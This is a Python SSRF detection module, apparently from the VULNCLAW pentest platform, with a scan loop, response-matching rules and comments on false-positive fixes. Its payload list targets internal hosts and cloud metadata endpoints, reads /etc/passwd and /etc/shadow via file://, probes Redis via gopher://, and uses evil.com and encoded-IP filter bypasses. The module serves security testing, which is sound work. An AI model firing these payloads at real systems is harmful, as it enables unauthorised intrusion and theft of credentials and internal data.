# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/net_ssrf_engines.py
"""net_ssrf_engines —— 由 net_engines.py（net_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import random
from urllib.parse import quote, unquote
from vulnclaw.core.utils import (
    async_get, async_post, build_attack_url, CLOUD_METADATA_ENDPOINTS,
)
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.oob_channel import local_oob_ldap_base, wait_local_oob
from vulnclaw.engines.base import (
    BaseEngine, is_server_output, is_likely_reflection,
    find_signature_outside_payload,
)
from typing import Dict, List, Optional, Tuple


#: SSRF 回显特征的**唯一权威串表**（服务 banner / 内网系统文件 / 云元数据专有串）。
#: 为什么单点维护：指标表（SSRF_INDICATORS）与回显证据表（_SSRF_REPLY_SIGNS）
#: 必须同一套口径 —— 两处各写一遍必然漂移，而漂移出来的**泛词**就是误报放大器
#: （2026-11-08 审计 M9/M10：旧指标表混进 '220' / 'SSH' / 'instance' /
#: '127.0.0.1' 等泛词，判定又是裸子串扫描 => 任意普通页面都能报出 High SSRF）。
SSRF_REPLY_SIGNS: tuple = (
    # Linux 系统文件（/etc/passwd、/proc/self/environ）
    "root:x:0:0", "root:*:0:0", "daemon:/usr/sbin",
    "PATH=/", "HOSTNAME=", "PWD=/",
    # Windows 系统文件（win.ini / 注册表）
    "[fonts]", "[extensions]", "for 16-bit app support", "HKEY_LOCAL_MACHINE",
    # SSH banner（**专有前缀**；裸 'SSH' / 'ssh' 已是泛词）
    "SSH-2.0-", "SSH-1.99-",
    # Redis / MongoDB / MySQL 专有应答串
    "-ERR unknown command", "redis_version:", "# Server",
    "It looks like you are trying to access MongoDB",
    "mysql_native_password",
    # 云元数据（AWS / GCP / Azure / 阿里云）**响应体**专有键名。
    # ⚠️ 2026-11-08 回放实测：本表曾含 "latest/meta-data" 与
    #    "iam/security-credentials" / "instance/attributes" / "computeMetadata" /
    #    "metadata.google.internal" / "100.100.100.200" / "instance-identity" ——
    #    这些**全是请求 URL 的路径或主机名**，不是云元数据的响应内容（AWS 返回的是
    #    键名清单：ami-id / hostname / instance-id …）。结果是"页面回显了注入的 URL"
    #    被当成"取回了元数据"：70 条历史样本回放中，SSRF 3 条里有 2 条仅因响应体
    #    出现 payload 自带的路径片段而仍然成立。这属于**第三形态恒真判据
    #    （签名属于自家 payload 的组成）**，必须从签表剔除，而不是靠调用方记得先剥离。
    "ami-id", "instance-id",
    # Elasticsearch / Kafka / Zookeeper / Memcached 专有串
    '"cluster_name"', '"number_of_nodes"', "Zookeeper version",
    "STAT pid", "STAT version",
    # Redis 无冒号形态（dict:// 回显：$1\r\nredis_version\r\n）
    "redis_version",
)

#: 权威表里**不能**单独当 High 判据的串（普通页面 / 教程 / 文档里也会出现）。
#: 它们仍留在 SSRF_REPLY_SIGNS 内 —— 长度差异分支只当"疑似"证据，不直接定 High。
_SSRF_NON_INDICATOR_SIGNS = frozenset((
    "PATH=/", "HOSTNAME=", "PWD=/", "# Server",
    "metadata.google.internal", "100.100.100.200", "latest/meta-data",
))


class SSRFEngine(BaseEngine):
    """SSRF 服务端请求伪造检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: HTTP/HTTPS 内网 IP/段回连（127.0.0.1、10/172/192 段、IPv6）、file:// 本地文件读取、云元数据端点、dict/gopher/ftp 等非 HTTP 协议、URL 绕过与地址变形（整数/十六进制 IP、DNS rebind）；命中可由交互式回显或 OOB 盲打（Interactsh / 本地回环）确认。
    - cannot_detect: 服务端不出网且无任何回显时无法确认（OOB 无效）；加密/不可解包的 HTTPS 链路中回连特征不可见；WAF 拦截使注入参数不生效；非参数级上下文（纯 GET 无注入点）不在覆盖范围。
    - 前置条件: 存在可由服务端作为请求目标发出去的 URL 类参数（url/path/redirect/callback 等）；服务端需会出站请求（DNS/HTTP OOB 通道可用或响应会回显）；目标可达。
    """

    name = "ssrf"
    description = "SSRF 服务端请求伪造检测引擎"

    # 覆盖全部 payload（内网IP/段、云元数据、file/dict/gopher/ftp 协议、
    # URL 绕过、地址变形、内网端口扫描）。
    # 历史：原max_payloads=20 会把协议/变形/端口段整体截断，导致真实扫描
    # 与 fixture 均漏检 file://、dict://、整数 IP 绕过、SSH banner 等核心场景。
    #
    # 2026-10-06 修正：20 → 80 **仍然不够**。实际 payload 总数已增长到 **89 条**
    # （注释里"≈70 个"早已过期，恰恰是它掩盖了截断问题），而端口扫描段
    # （SSH/MySQL/PostgreSQL/Redis/MongoDB/ES/Kafka/Zookeeper/Memcached）
    # 的起始索引**正好是 80** ⇒ `payloads[:80]` 只取索引 0..79，
    # **整段 9 条端口 payload 被整段切掉**（实测 `get_payloads('url')`
    # 返回 80 条且不含任何 `:22`）。
    # 症状：`tests/fixtures/engines/ssrf.yaml::ssh_banner_reflected`
    # 在 fixture_health_check 里长期报 BAD（假正例）——
    # **不是 fixture 写错，是引擎够不着那个 payload**。
    #
    # ⇒ 改为不设上限（None = 全量）。理由：SSRF 的判定是"任一payload 命中"
    #   ⇒ 截断只损失覆盖、不产生误报；端口扫描段承载的是内网服务识别能力，
    #   砍掉等于能力回退。慢速场景仍由 is_static（payloads[:8]）与
    #   compliant 模式（每 payload sleep 0.3）另行控制，不受此处影响。
    # 回归锁：tests/test_ssrf_payload_coverage.py 断言端口段全量可达。
    max_payloads = None  # 全量（89 条）——勿再改小，会切掉端口扫描段

    # 优先测试的参数名
    priority_params = [
        "url", "path", "redirect", "redirect_uri", "callback", "return",
        "next", "goto", "src", "source", "file", "load", "fetch",
        "proxy", "dest", "target", "link", "href", "image", "img",
        "avatar", "profile_picture", "photo", "cover", "thumbnail",
        "download", "export", "import", "backup", "restore",
        "webhook", "callback_url", "return_url", "success_url",
        "failure_url", "error_url", "cancel_url"
    ]

    # ===== SSRF Payload =====
    payloads = [
        # ===== 内网 IP 探测 =====
        ("http://127.0.0.1", "localhost"),
        ("http://127.0.0.1:80", "localhost:80"),
        ("http://127.0.0.1:8080", "localhost:8080"),
        ("http://127.0.0.1:443", "localhost:443"),
        ("http://0.0.0.0", "0.0.0.0"),
        ("http://localhost", "localhost域名"),
        ("http://localhost:8080", "localhost域名:8080"),
        ("http://[::1]", "IPv6 localhost"),
        ("http://[::1]:8080", "IPv6 localhost:8080"),

        # ===== 内网 IP 段 =====
        ("http://10.0.0.1", "10.0.0.1"),
        ("http://10.0.0.1:80", "10.0.0.1:80"),
        ("http://10.0.0.2", "10.0.0.2"),
        ("http://172.16.0.1", "172.16.0.1"),
        ("http://172.17.0.1", "172.17.0.1"),
        ("http://172.18.0.1", "172.18.0.1"),
        ("http://192.168.1.1", "192.168.1.1"),
        ("http://192.168.1.1:80", "192.168.1.1:80"),
        ("http://192.168.0.1", "192.168.0.1"),
        ("http://192.168.100.1", "192.168.100.1"),

        # ===== 云元数据（统一权威清单，避免与云容器/业务逻辑引擎硬编码不一致） =====
        *CLOUD_METADATA_ENDPOINTS,

        # ===== 文件协议 =====
        ("file:///etc/passwd", "file协议-passwd"),
        ("file:///etc/hosts", "file协议-hosts"),
        ("file:///proc/self/environ", "file协议-environ"),
        ("file:///c:/windows/win.ini", "file协议-win.ini"),
        ("file:///etc/shadow", "file协议-shadow"),
        ("file:///var/log/apache/access.log", "file协议-apache日志"),
        ("file:///var/log/nginx/access.log", "file协议-nginx日志"),

        # ===== 其他协议 =====
        ("dict://127.0.0.1:6379/info", "dict协议-Redis"),
        ("dict://127.0.0.1:3306", "dict协议-MySQL"),
        ("dict://127.0.0.1:5432", "dict协议-PostgreSQL"),
        ("gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a", "gopher协议-Redis"),
        ("ftp://127.0.0.1", "ftp协议"),
        ("ftp://127.0.0.1:21", "ftp协议:21"),
        ("ftp://anonymous:anonymous@127.0.0.1", "ftp匿名登录"),
        ("http://localhost:9200", "Elasticsearch"),
        ("http://localhost:5601", "Kibana"),
        ("http://localhost:9090", "Prometheus"),
        ("http://localhost:3000", "Grafana"),
        ("http://localhost:8080/actuator/env", "Spring Actuator"),
        ("http://localhost:8080/druid/index.html", "Druid监控"),

        # ===== URL 绕过 =====
        ("http://127.0.0.1@evil.com", "@绕过"),
        ("http://evil.com@127.0.0.1", "@绕过反向"),
        ("http://127.0.0.1#evil.com", "#绕过"),
        ("http://127.0.0.1.evil.com", "域名伪装"),
        ("http://127.0.0.1%23evil.com", "%23绕过"),
        ("http://127.0.0.1%2f..", "路径绕过"),
        ("http://127.0.0.1/../evil.com", "目录绕过"),
        ("http://127.0.0.1:80@evil.com", "端口绕过"),

        # ===== DNS rebind / 通配解析域名（解析到 127.0.0.1，绕过域名黑名单）=====
        ("http://127.0.0.1.nip.io", "DNS rebind(nip.io)"),
        ("http://localtest.me", "DNS rebind(localtest.me)"),
        ("http://rebind-vlcc.internal", "DNS rebind(内网域名)"),

        # ===== 地址变形（整数/十六进制/短IP/八进制） =====
        ("http://2130706433", "整数IP-127.0.0.1"),
        ("http://2130706433:8080", "整数IP-127.0.0.1:8080"),
        ("http://0x7f000001", "十六进制IP"),
        ("http://0x7f000001:8080", "十六进制IP:8080"),
        ("http://0x7f.0.0.1", "十六进制分段IP"),
        ("http://0x7f.0.0.1:8080", "十六进制分段IP:8080"),
        ("http://127.1", "短IP"),
        ("http://127.1:8080", "短IP:8080"),
        ("http://0177.0.0.1", "八进制IP"),
        ("http://0177.0.0.1:8080", "八进制IP:8080"),

        # ===== 内网端口扫描 =====
        ("http://127.0.0.1:22", "SSH端口"),
        ("http://127.0.0.1:3306", "MySQL端口"),
        ("http://127.0.0.1:5432", "PostgreSQL端口"),
        ("http://127.0.0.1:6379", "Redis端口"),
        ("http://127.0.0.1:27017", "MongoDB端口"),
        ("http://127.0.0.1:9200", "Elasticsearch端口"),
        ("http://127.0.0.1:9092", "Kafka端口"),
        ("http://127.0.0.1:2181", "Zookeeper端口"),
        ("http://127.0.0.1:11211", "Memcached端口"),
    ]

    # ===== Payload 家族保全（2026-10-31 fixer8791net：poc_meta_lab 8791 归因）=====
    # 根因链（实测 probe_ssrf_limit.py）：
    #   phases_taskgen.py:3427  crawl_noparam_ssrf 任务写死 `"payload_limit": 10`
    # → phases_executor.py:3304 `engine.max_payloads = payload_limit`（=10）
    # → base.py:807 `result = payloads[:max_count]` —— **无家族语义的硬截断**。
    # 本类 payload 顺序：内网 IP(0-8) / 内网段(9-18) / **云元数据(19+)** / file /
    # 协议 / 绕过 / DNS rebind / 地址变形 / 端口扫描(80+)。payloads[:10] 全是
    # 内网 IP 与 10.0.0.1，**整段 169.254.169.254 永远发不出去**。
    # poc_meta_lab /api/fetch（scripts/poc_meta_lab.py:171）只认 "169.254.169.254"
    # ⇒ 复扫 ran 但 findings=0，8.2s 全耗在 :615 `wait_local_oob(timeout=8)` 空等上。
    # 实测：limit=10→None、limit=5→None、limit=20→SSRF(AWS EC2 元数据)/High、
    #       limit=None→SSRF(AWS EC2 元数据)/High 0.029s。
    # 修法：截断后按家族补齐代表载荷（只增不减）。SSRF 判定是「任一 payload 命中 +
    # 响应特征匹配」，补载荷只提高召回、不产生误报（误报由 SSRF_INDICATORS 把关）。
    SSRF_PAYLOAD_FAMILY_REPS = (
        "http://169.254.169.254/latest/meta-data/",                    # 云元数据 AWS
        "http://metadata.google.internal/computeMetadata/v1/",         # 云元数据 GCP
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",  # Azure
        "file:///etc/passwd",                                          # file 协议
        "dict://127.0.0.1:6379/info",                                  # dict 协议
        "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a",         # gopher 协议
        "http://127.0.0.1@evil.com",                                   # URL 绕过
        "http://127.0.0.1.nip.io",                                     # DNS rebind
        "http://2130706433",                                           # 地址变形
        "http://127.0.0.1:22",                                         # 内网端口扫描
    )

    def get_payloads(self, param: str = None, max_count: int = None):
        """家族保全版截断（覆盖 base.py:796）。

        base.py:807 的 `payloads[:max_count]` 会把云元数据/协议/变形/端口段整段
        切掉（依据见 SSRF_PAYLOAD_FAMILY_REPS 上方注释与 probe_ssrf_limit.py 实测）。
        此处在**原预算内**按家族替换出席位：
          · 缺席家族的代表排在**最前**（超时/早停场景下先拿到高价值家族）；
          · 再用原 head 补满预算；**总数恒等于原 `_limit`，一条不多发**。

        这也是 tests/test_engines_core.py:1503（负例请求数上限 10）与
        tests/test_engine_adversarial.py:153（500 基线 ≤14）的硬约束所在：
        「保家族」绝不能变成「多发请求」。因此修法是**预算内替换**而不是追加 ——
        总数严格不超过原 `_limit`，只把 head 里同家族的冗余成员让位给缺席家族的代表。
        """
        _limit = max_count if max_count is not None else self.max_payloads
        head = list(super().get_payloads(param, _limit) or [])
        if _limit is None:
            return head
        try:
            _have = {str(p[0]) for p in head if p}
            _missing = []
            for rep in self.SSRF_PAYLOAD_FAMILY_REPS:
                if rep in _have:
                    continue
                for item in self.payloads or ():
                    if item and str(item[0]) == rep:
                        _missing.append(item)
                        _have.add(rep)
                        break
            if not _missing:
                return head
            # 家族代表优先打头（先到先 Engineering：超时/早停场景下先拿到高价值家族），
            # 再用 head 补齐到原预算；缺失家族多于预算时只保留代表，总数恒定不增。
            if len(_missing) >= _limit:
                return [tuple(x) for x in _missing[:_limit]]
            return [tuple(x) for x in _missing] + head[: max(0, _limit - len(_missing))]
        except Exception:  # noqa: BLE001 - 保全失败退回基类结果，绝不影响主流程
            return head

    # ===== SSRF 响应特征（2026-11-08 收紧：泛词恒真 => 误报放大器）=====
    # 口径（与模块级 SSRF_REPLY_SIGNS **单一权威表**同源，不造第二套判据）：
    #   ① 指标表 = 权威表里**可作 High 判据**的专有串；普通页面 / 文档里也会出现
    #      的串在 _SSRF_NON_INDICATOR_SIGNS 内显式排除；
    #   ② 数字类（'220' 等）**不进串表**（裸 anywhere 命中 = 恒真），改由
    #      _SSRF_PROTOCOL_PATTERNS 做**协议应答位置专用判定**；
    #   ③ 'internal_secret' 是靶场 / 自建服务的 SSRF 回显标记
    #      （tests/test_detection_line1.py 钉住）。
    SSRF_INDICATORS = [
        s for s in SSRF_REPLY_SIGNS if s not in _SSRF_NON_INDICATOR_SIGNS
    ] + ['internal_secret']

    #: 协议应答形态的**专用判据**（数字类不允许裸 anywhere 命中）。
    #: 口径：应答码必须落在**协议应答位置**（行首 / 引用前缀 '>' 之后），且同行
    #: 带该协议的**特征形态** => "220 items"、"API version 220" 这类普通页面
    #: 数字不命中，而真 SMTP / FTP banner 命中。
    _SSRF_PROTOCOL_PATTERNS = (
        # SMTP / FTP 220 greeting（220 mail.x ESMTP Postfix / 220 ProFTPD 1.3.5）
        re.compile(
            r'(?im)(?:^|>)[ \t]*220[ \t]+[^\r\n]*'
            r'\b(?:esmtp|smtp|proftpd|vsftpd|pure-?ftpd|filezilla)\b'
        ),
        # SMTP 250 能力行（250-AUTH PLAIN / 250-SIZE ... / 250-STARTTLS）
        re.compile(
            r'(?im)(?:^|>)[ \t]*250[ \t]*-[ \t]*'
            r'(?:AUTH|PIPELINING|SIZE|STARTTLS|DSN|ENHANCEDSTATUSCODES|8BITMIME)\b'
        ),
        # SMTP 错误应答（421 / 450 / 500 / 502 / 503 / 554，带 SMTP 特征形态）
        re.compile(
            r'(?im)(?:^|>)[ \t]*(?:421|450|500|502|503|554)[ \t]+[^\r\n]*'
            r'\b(?:esmtp|smtp)\b'
        ),
        # Docker Engine API /version 的专有 JSON 字段
        re.compile(r'(?i)"(?:ApiVersion|MinAPIVersion|DockerRootDir)"[ \t]*:[ \t]*"\d'),
        # SSH 主机公钥行（ssh-rsa AAAA... / ssh-ed25519 AAAA...）
        re.compile(
            r'(?im)^[ \t]*ssh-(?:rsa|dss|ed25519|ecdsa-sha2-nistp\d+)'
            r'[ \t]+AAAA[A-Za-z0-9+/]{20,}'
        ),
        # MySQL 真 greeting（版本号 + build 形态且在行首；裸 'MySQL' 是泛词）
        re.compile(
            r'(?im)^[ \t]*\d+\.\d+\.\d+[ \t]*-[ \t]*'
            r'(?:debug|log|commercial)\b'
        ),
        # PostgreSQL / MongoDB 真 greeting（产品名 + 版本号）
        re.compile(r'(?im)^[ \t]*PostgreSQL[ \t]+\d+\.\d+'),
        re.compile(r'(?im)^[ \t]*MongoDB[ \t]+shell[ \t]+version[ \t]+v\d+\.\d+'),
    )

    #: 云元数据的**专有键名 / 路径**（普通页面不会带这些形态）。
    _SSRF_CLOUD_KEYS = (
        'ami-id', 'instance-id', 'instance-identity',
        'iam/security-credentials', 'ram/security-credentials',
        'computeMetadata', 'instance/attributes', 'Metadata-Flavor',
    )

    #: 云元数据 JSON 文档（AWS IMDS / Azure IMDS / GCP）的**专有键**。
    #: 必须是 JSON 键值形态（"key": "value"）=> 页面里的普通 JS 变量名不命中。
    _SSRF_CLOUD_JSON_RE = re.compile(
        r'(?i)"(?P<cloud_key>amiId|instanceId|instanceType|availabilityZone'
        r'|privateIp|reservationId|ownerId|resourceGroupName|subscriptionId'
        r'|vmSize|vmId|azEnvironment|machineType|machineId|projectId)"'
        r'[ \t]*:[ \t]*"'
    )

    #: 上述 JSON 键里**单独出现即可判定**的强专有键（弱键如 instanceId /
    #: privateIp 需要成组出现，避免命中普通前端页面里的 JS 对象）。
    _SSRF_CLOUD_JSON_STRONG = frozenset((
        'amiid', 'instancetype', 'availabilityzone', 'reservationid', 'ownerid',
        'resourcegroupname', 'subscriptionid', 'vmsize', 'vmid', 'azenvironment',
        'machinetype', 'machineid', 'projectid',
    ))


    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 SSRF 漏洞

        检测流程：
        1. 快速探测：识别可能的 SSRF 参数
        2. 逐个测试 Payload
        3. 检测响应特征
        4. WAF 检测与绕过
        """
        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        # ===== 1. 快速探测：识别 SSRF 参数 =====
        if not await self._is_ssrf_param(url, param, parsed_query, session):
            self.log_debug(f"参数 {param} 不像是 SSRF 参数，跳过检测")
            return None

        # ===== 2. 获取 Payload =====
        payloads = self.reorder_payloads_by_param(param)

        # 如果是静态资源，减少 Payload
        if is_static:
            payloads = payloads[:8]

        # ===== 2.5 OOB 盲打通道（Interactsh 或本地回环，⑦）=====
        # 注入 http://<scanid>.<interactsh-domain>/ 到 url/redirect/file 参数，
        # DNS/HTTP 轮询命中即确认真 SSRF（不依赖响应回显，天然抗 WAF/CDN 过滤）；
        # 私网目标启用本地回环（settings.oob_base_url）时走 127.0.0.1 监听器闭环。
        interactsh_domain = kwargs.get('interactsh_domain', None)
        from vulnclaw.config import settings as _st
        _local_loop_active = bool(str(_st.oob_base_url or "").strip())
        if interactsh_domain or _local_loop_active:
            oob_finding = await self._test_ssrf_oob(
                url, param, parsed_query, session, interactsh_domain
            )
            if oob_finding:
                return oob_finding

        # ===== 3. 主检测循环 =====
        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                # 2026-10-18：控制面哨兵（[REQUEST-FAILED] / [REQUEST-DEDUPLICATED] /
                # [REQUEST-BREAKER] / [REQUEST-BUDGET] / Blocked by egress/…）不是服务端输出，
                # 其正文里的 127.0.0.1 / localhost 只是框架在自述"我没真的发出去"。
                # 跳过本 payload —— **只收紧"本次无可用证据"，不放宽任何判定口径**：
                # 两侧都是真实响应时，下方 _has_ssrf_indicator / 云元数据 / diff 分支行为不变。
                if not is_server_output(status, text):
                    self.log_debug(f"非服务端响应 (status={status})，跳过 payload: {payload[:30]}")
                    continue

                # ===== 检测 WAF =====
                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # ===== 检测 SSRF 响应特征（剥离 payload 反射后再匹配，防回显型误报）=====
                stripped_text = self._strip_payload_refl(text, payload)
                if self._has_ssrf_indicator(stripped_text):
                    evidence = self._extract_ssrf_evidence(text, payload)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF({desc})',
                        'engine_confidence': '高',
                        'severity': 'High',
                        'confidence': 'high',
                        'evidence': evidence,
                        'diff_ratio': 0.5
                    }

                # ===== 检测云元数据 =====
                if self._is_cloud_metadata(stripped_text):
                    # 2026-10-19（去重）：云元数据命中即返回。原实现会继续落到
                    # 下方"响应长度异常"分支 —— 同一条 URL 对同一 payload 产出
                    # 两个 finding（云元数据 + 疑似），第二个纯属噪声。
                    # _is_cloud_metadata 命中本身就是"响应内容异常"的真信号，
                    # 不需要再靠长度 diff 补一刀。
                    _cm_diff, _cm_ratio = self.has_response_diff(
                        normal_resp,
                        (status, text, {}),
                        threshold=0.3
                    )
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-云元数据({desc})',
                        'engine_confidence': '高',
                        'evidence': f"检测到云元数据: {self._extract_cloud_metadata(text)}",
                        'diff_ratio': _cm_ratio,
                        'cloud_metadata': True
                    }

                # ===== 检测响应长度异常 =====
                # ⚠️ 2026-10-28 靶场实测：此分支原本是
                #     `if has_diff and len(text) > 100:` ⇒ 报 `SSRF-疑似`
                # **这是恒真判据**：把 `http://127.0.0.1` 之类的 payload 注入
                # 任意参数（哪怕目标根本不发请求），响应长度也必然变化
                # （payload 字符串本身被回显/被拼进查询）。
                # 实测后果（hard_lab，9 个 GT 端点）：
                #   · `/input_xss?q=` 被报成 `SSRF-疑似(localhost:80)`
                #   · `/ssrf?url=` 反而报成 `命令注入-疑似`
                # 即"长度变化"既产生误报、又掩盖真类型。
                #
                # 现在：长度变化**只能作为"值得继续验证"的信号**，
                # 不能单独产出 SSRF finding。要成立必须另有真证据：
                #   ① 响应体里出现内网服务特征（banner / 元数据键 / 内网 HTML）；
                #   ② OOB 通道收到回连（由调用方/make_probe 闭环判定）。
                # 拿不到真证据 ⇒ **不报**（fail-closed），只留 debug 线索。
                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.3
                )
                if has_diff and len(text) > 100:
                    real_evidence = self._ssrf_reply_evidence(text, payload)
                    if not real_evidence:
                        # 只有长度变化，没有内网回显特征 ⇒ 不足以判 SSRF
                        self.log_debug(
                            f"SSRF 长度变化 {diff_ratio:.1%} 但无内网回显特征 "
                            f"⇒ 不判（反射/回显不足以证明服务端出站）: {param}")
                        continue
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且命中内网回显特征: {real_evidence}"),
                        'diff_ratio': diff_ratio,
                        'ssrf_reply_evidence': real_evidence,
                    }

            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"SSRF 检测异常 {param}: {e}")

        return None

    async def _is_ssrf_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        """判断参数是否可能用于 SSRF"""
        # 检查参数名
        for p in self.priority_params:
            if p == param.lower():
                return True

        # 2026-10-19（误报放大器修复，fail-closed）：参数值本身是 URL 形态
        # （http(s):// 或协议相对 // 开头）⇒ 该参数承载的是"请求目标"，
        # 是 SSRF 的高置信召回信号，无需探测直接放行。
        original_value = ""
        try:
            from urllib.parse import parse_qs as _parse_qs, urlsplit as _urlsplit
            _query = _urlsplit(url).query or parsed_query or ""
            original_value = (_parse_qs(_query).get(param) or [""])[0]
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")
        value_lower = (original_value or "").strip().lower()
        if value_lower.startswith(("http://", "https://", "//")):
            return True

        # 尝试简单的 SSRF 探测
        try:
            test_payload = "http://127.0.0.1:8080"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5)

            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            # 如果响应中包含 URL 相关关键词，可能是 SSRF
            url_keywords = ['http', 'url', 'redirect', 'location', 'fetch']
            if any(kw in text.lower() for kw in url_keywords):
                return True
            # 2026-10-19：探测响应直接命中 SSRF 指标（云 metadata / 内网特征）
            # ⇒ 服务端把我们注入的目标请求出去并返回了特征内容，这是内容级证据
            # （与 _has_ssrf_indicator 同源），属强召回信号，非报告层硬补。
            if self._has_ssrf_indicator(text):
                return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

        # 2026-10-19：兜底由 return True 改为 return False（fail-closed）。
        # 原逻辑"证明不了是 SSRF 参数就当它是" ⇒ payload 打任意参数（误报放大器）；
        # 上面已有三路召回信号：① 参数名 priority_params ② 探测响应含 URL 关键词
        # ③ 参数值本身是 URL 形态。三路都不命中 ⇒ 按"非 SSRF 参数"跳过。
        return False

    @staticmethod
    def _strip_payload_refl(text: str, payload: str) -> str:
        """剥离响应中 payload 的反射形态，返回剩余文本（防回显型误报）。

        与 K 轮'响应出现次数 > payload 内嵌次数才算命中的防御一致：
        payload 里的 localhost/127.0.0.1 被页面原样回显时不构成 SSRF 特征。
        """
        if not text or not payload:
            return text or ""
        out = text
        for form in {
            payload,
            quote(payload, safe=""),
            unquote(payload),
            payload.replace("@", "%40"),
        }:
            if form:
                out = out.replace(form, "")
        return out

    def _has_ssrf_indicator(self, text: str) -> bool:
        """检测 SSRF 响应特征（**专用判定**，不是裸子串扫描）。

        三层口径：
        ① 协议应答形态（数字类专用判定）：应答码必须落在**协议应答位置**
           （行首 / 引用前缀后）且同行带协议特征形态 => "220 items" 这类
           普通页面数字不命中，真 SMTP / FTP banner 命中；
        ② 服务 banner / 内网系统文件 / 云元数据的**专有串**
           （SSRF_INDICATORS，与 SSRF_REPLY_SIGNS 同一套证据口径，
           大小写不敏感）；
        ③ 云元数据专有形态（复用 _is_cloud_metadata 单一判据）。

        ⚠️ 历史缺陷（2026-11-08 修复，审计 M9/M10）：旧实现是"表内任意串
        anywhere 命中"，而旧表混着 '220' / 'SSH' / 'ssh' / 'instance' /
        'api-version' / 'HELO' / 'EHLO' / '127.0.0.1' / 'localhost' /
        'MySQL' / 'Redis' / 'root:' 等**泛词** => 任意页面含这些词就报
        High SSRF（误报放大器）。
        """
        body = str(text or "")
        if not body.strip():
            return False

        # ① 协议应答形态（数字类专用判定，不允许裸 anywhere）
        for pattern in self._SSRF_PROTOCOL_PATTERNS:
            try:
                if pattern.search(body):
                    return True
            except Exception:  # noqa: BLE001 - 单个正则异常不影响主判定
                continue

        # ② 服务 banner / 系统文件 / 云元数据专有串
        low = body.lower()
        for indicator in self.SSRF_INDICATORS:
            if indicator.lower() in low:
                return True

        # ③ 云元数据专有形态（JSON 文档 / 专有键名）
        if self._is_cloud_metadata(body):
            return True
        return False

    def _extract_ssrf_evidence(self, text: str, payload: str) -> str:
        """提取 SSRF 证据"""
        # 提取 Payload 中的域名/IP
        url_match = re.search(r'http://([^/\s"\']+)', payload)
        if url_match:
            target = url_match.group(1)
            if target in text:
                return f"响应中包含目标地址: {target}"

        # 提取云元数据特征
        for indicator in ['ami-id', 'instance-id', 'meta-data', 'user-data']:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        return text[:200]

    def _is_cloud_metadata(self, text: str) -> bool:
        """检测是否为云元数据响应（**专用判定**：专有键名 / JSON 键形态）。

        ⚠️ 2026-11-08 收紧：旧表含 'meta-data' / 'user-data' / 'project-id' /
        'service-accounts' / 'security-credentials' 等**普通页面也可能出现**的
        泛词 => 正文里出现 "user-data"、"service-accounts" 就被判成云元数据
        SSRF（与 SSRF_INDICATORS 同源的恒真放大器）。
        """
        body = str(text or "")
        if not body.strip():
            return False
        low = body.lower()
        for indicator in self._SSRF_CLOUD_KEYS:
            if indicator.lower() in low:
                return True
        try:
            keys = set()
            for match in self._SSRF_CLOUD_JSON_RE.finditer(body):
                keys.add(match.group("cloud_key").lower())
            if len(keys) >= 2:
                return True
            for key in keys:
                if key in self._SSRF_CLOUD_JSON_STRONG:
                    return True
        except Exception:  # noqa: BLE001 - 正则异常不影响主判定
            pass
        return False

    #: 内网服务/系统文件的**回显特征**（只有真被服务端取回才会出现）。
    #: 为什么必须白名单而不是"长度变化"：payload 字符串被目标页面反射
    #: （`<input value="http://127.0.0.1">`）同样让长度变化，但**什么都没证明**。
    #: 这些串的共同点：它们只可能来自**被请求的那个内网目标**的响应体。
    #: 内网服务/系统文件的**回显特征**（引用模块级权威表 SSRF_REPLY_SIGNS，
    #: 与 SSRF_INDICATORS 同一套口径 —— 不允许两张表各写一遍而漂移）。
    #: 为什么必须白名单而不是"长度变化"：payload 字符串被目标页面反射
    #: （例如 <input value="http://127.0.0.1">）同样让长度变化，但**什么都没证明**。
    #: 这些串的共同点：它们只可能来自**被请求的那个内网目标**的响应体。
